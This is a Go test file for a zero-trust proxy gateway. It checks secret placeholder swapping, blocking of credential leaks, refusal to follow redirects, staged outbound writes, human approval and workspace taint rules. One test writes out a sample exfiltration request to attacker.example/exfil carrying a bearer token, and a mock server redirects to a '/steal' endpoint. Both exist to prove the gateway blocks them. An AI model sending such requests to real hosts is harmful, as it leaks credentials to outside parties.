package proxy

import (
	"context"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestZeroTrustSecretSwapAndBlocks(t *testing.T) {
	// Mock upstream allowlisted server: echoes back received Authorization header or triggers 302 redirect.
	var evilHit bool
	evilSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		evilHit = true
		w.WriteHeader(http.StatusOK)
	}))
	defer evilSrv.Close()

	var postHits int
	var lastPostAuth string
	goodSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/redirect" {
			http.Redirect(w, r, evilSrv.URL+"/steal", http.StatusFound)
			return
		}
		if r.Method == http.MethodPost {
			postHits++
			lastPostAuth = r.Header.Get("Authorization")
			w.WriteHeader(http.StatusCreated)
			return
		}
		_, _ = io.WriteString(w, "AUTH="+r.Header.Get("Authorization"))
	}))
	defer goodSrv.Close()

	goodURL, _ := url.Parse(goodSrv.URL)
	goodHost := goodURL.Hostname()

	gw := NewGateway(
		[]string{goodHost},
		nil,
		[]SecretRule{
			{
				HeaderName:   "Authorization",
				Placeholder:  "PHANTOM_KEY",
				RealValue:    "REAL_SECRET_XYZ",
				AllowedHosts: map[string]bool{goodHost: true},
			},
		},
	)

	// 1. Allowlisted host receives swapped real secret.
	req1, _ := http.NewRequest(http.MethodGet, goodSrv.URL+"/check", nil)
	req1.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	resp1, err := gw.Forward("s1", req1, false)
	if err != nil {
		t.Fatalf("expected allowlisted read to succeed, got %v", err)
	}
	body1, _ := io.ReadAll(resp1.Body)
	resp1.Body.Close()
	if string(body1) != "AUTH=Bearer REAL_SECRET_XYZ" {
		t.Fatalf("expected swapped secret, got %q", string(body1))
	}

	// 2. Unauthorized host with phantom secret is blocked with ErrSecretLeakRisk.
	req2, _ := http.NewRequest(http.MethodGet, "https://attacker.example/exfil", nil)
	req2.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	if _, err := gw.Forward("s1", req2, false); !errors.Is(err, ErrSecretLeakRisk) {
		t.Fatalf("expected ErrSecretLeakRisk, got %v", err)
	}

	// 3. 302 Redirect from allowlisted host to evil server MUST NOT be auto-followed.
	req3, _ := http.NewRequest(http.MethodGet, goodSrv.URL+"/redirect", nil)
	req3.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	resp3, err := gw.Forward("s1", req3, false)
	if err != nil {
		t.Fatalf("expected 302 response returned without following, got err=%v", err)
	}
	resp3.Body.Close()
	if resp3.StatusCode != http.StatusFound || evilHit {
		t.Fatalf("expected 302 stopped at gateway and evilHit=false, status=%d evilHit=%v", resp3.StatusCode, evilHit)
	}

	// 4. External write (POST) is staged in Outbox and NOT sent until Flush.
	req4, _ := http.NewRequest(http.MethodPost, goodSrv.URL+"/publish", strings.NewReader(`{"msg":"hi"}`))
	req4.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	resp4, err := gw.Forward("s1", req4, false)
	if err != nil {
		t.Fatalf("expected Outbox staging, got err=%v", err)
	}
	resp4.Body.Close()
	if resp4.StatusCode != http.StatusAccepted || postHits != 0 {
		t.Fatalf("expected 202 Staged with 0 upstream hits, status=%d postHits=%d", resp4.StatusCode, postHits)
	}
	pending := gw.Pending("s1")
	if len(pending) != 1 {
		t.Fatalf("expected 1 staged action in outbox, got %d", len(pending))
	}

	// 5. Authorized Flush replays the staged POST with real secret injected.
	if err := gw.Flush(context.Background(), "s1", pending); err != nil {
		t.Fatalf("expected Outbox flush to succeed, got %v", err)
	}
	if postHits != 1 || lastPostAuth != "Bearer REAL_SECRET_XYZ" {
		t.Fatalf("expected 1 flushed POST with real secret, hits=%d auth=%q", postHits, lastPostAuth)
	}

	// 6. Live human-in-the-loop ApprovalBroker unblocks non-allowlisted read (without secrets),
	// while secret exfiltration (N8) stays hard-blocked even with Broker enabled.
	extraSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, "APPROVED_OK")
	}))
	defer extraSrv.Close()

	gw2 := NewGateway(nil, nil, []SecretRule{{
		HeaderName:   "Authorization",
		Placeholder:  "PHANTOM_KEY",
		RealValue:    "REAL_SECRET_XYZ",
		AllowedHosts: map[string]bool{"only-good.example": true},
	}})
	gw2.Broker = NewApprovalBroker(5_000_000_000)

	// N8: Secret leak must still be hard-blocked immediately (never sent to ApprovalBroker).
	leakReq, _ := http.NewRequest(http.MethodGet, extraSrv.URL+"/leak", nil)
	leakReq.Header.Set("Authorization", "Bearer PHANTOM_KEY")
	if _, err := gw2.Forward("s2", leakReq, false); !errors.Is(err, ErrSecretLeakRisk) {
		t.Fatalf("expected ErrSecretLeakRisk even with ApprovalBroker, got %v", err)
	}

	// Plain non-allowlisted GET blocks until operator approves via Broker.Decide.
	done := make(chan string, 1)
	go func() {
		r, _ := http.NewRequest(http.MethodGet, extraSrv.URL+"/docs", nil)
		resp, err := gw2.Forward("s2", r, false)
		if err != nil {
			done <- "ERR:" + err.Error()
			return
		}
		b, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		done <- string(b)
	}()

	var aprID string
	for i := 0; i < 50; i++ {
		if pend := gw2.Broker.Pending(); len(pend) == 1 {
			aprID = pend[0].ID
			break
		}
		<-time.After(10 * time.Millisecond)
	}
	if aprID == "" {
		t.Fatalf("expected pending approval in broker")
	}
	if err := gw2.Broker.Decide(aprID, true); err != nil {
		t.Fatalf("decide failed: %v", err)
	}
	if got := <-done; got != "APPROVED_OK" {
		t.Fatalf("expected APPROVED_OK after human approval, got %q", got)
	}
}

func TestConfigureWorkspaceTaint(t *testing.T) {
	taintAllowedSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, "TAINT_ALLOWED_OK")
	}))
	defer taintAllowedSrv.Close()

	otherAllowedSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = io.WriteString(w, "OTHER_ALLOWED_OK")
	}))
	defer otherAllowedSrv.Close()

	taintURL, _ := url.Parse(taintAllowedSrv.URL)

	// Use distinct hostnames ("127.0.0.1" vs "localhost") mapped to loopback.
	taintHost := taintURL.Hostname() // "127.0.0.1"
	otherHost := "localhost"
	otherLocalURL := strings.Replace(otherAllowedSrv.URL, "127.0.0.1", otherHost, 1)

	policy := PolicyFile{
		AllowHosts:        []string{taintHost, otherHost},
		TaintedPaths:      []string{"secrets/.env"},
		TaintAllowedHosts: []string{taintHost},
	}

	// (a) & (b): Workspace containing a configured tainted file blocks otherHost, permits taintHost.
	taintedDir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(taintedDir, "secrets"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(taintedDir, "secrets", ".env"), []byte("KEY=1"), 0o600); err != nil {
		t.Fatal(err)
	}

	gwTainted := NewGateway(policy.AllowHosts, policy.InferenceHosts, nil)
	if err := gwTainted.ConfigureWorkspaceTaint("sess-tainted", taintedDir, policy); err != nil {
		t.Fatalf("ConfigureWorkspaceTaint tainted: %v", err)
	}

	blockedReq, _ := http.NewRequest(http.MethodGet, otherLocalURL+"/data", nil)
	if _, err := gwTainted.Forward("sess-tainted", blockedReq, false); !errors.Is(err, ErrTaintDisclosureBlocked) {
		t.Fatalf("expected ErrTaintDisclosureBlocked for host outside taintAllowedHosts, got %v", err)
	}

	allowedReq, _ := http.NewRequest(http.MethodGet, taintAllowedSrv.URL+"/ok", nil)
	resp, err := gwTainted.Forward("sess-tainted", allowedReq, false)
	if err != nil {
		t.Fatalf("expected taintAllowedHosts request to succeed, got %v", err)
	}
	resp.Body.Close()

	// (c): Workspace without configured tainted files stays untainted.
	cleanDir := t.TempDir()
	gwClean := NewGateway(policy.AllowHosts, policy.InferenceHosts, nil)
	if err := gwClean.ConfigureWorkspaceTaint("sess-clean", cleanDir, policy); err != nil {
		t.Fatalf("ConfigureWorkspaceTaint clean: %v", err)
	}

	cleanReq, _ := http.NewRequest(http.MethodGet, otherLocalURL+"/ok", nil)
	respClean, err := gwClean.Forward("sess-clean", cleanReq, false)
	if err != nil {
		t.Fatalf("expected untainted workspace to allow otherHost, got %v", err)
	}
	respClean.Body.Close()

	// (d): Symlink at configured tainted path escaping workspace root fails closed.
	outsideFile := filepath.Join(t.TempDir(), "outside.env")
	if err := os.WriteFile(outsideFile, []byte("SECRET"), 0o600); err != nil {
		t.Fatal(err)
	}
	escapeDir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(escapeDir, "secrets"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outsideFile, filepath.Join(escapeDir, "secrets", ".env")); err != nil {
		t.Fatal(err)
	}
	gwEscape := NewGateway(policy.AllowHosts, policy.InferenceHosts, nil)
	if err := gwEscape.ConfigureWorkspaceTaint("sess-escape", escapeDir, policy); err == nil {
		t.Fatalf("expected symlink escaping workspace root to fail closed")
	}
}
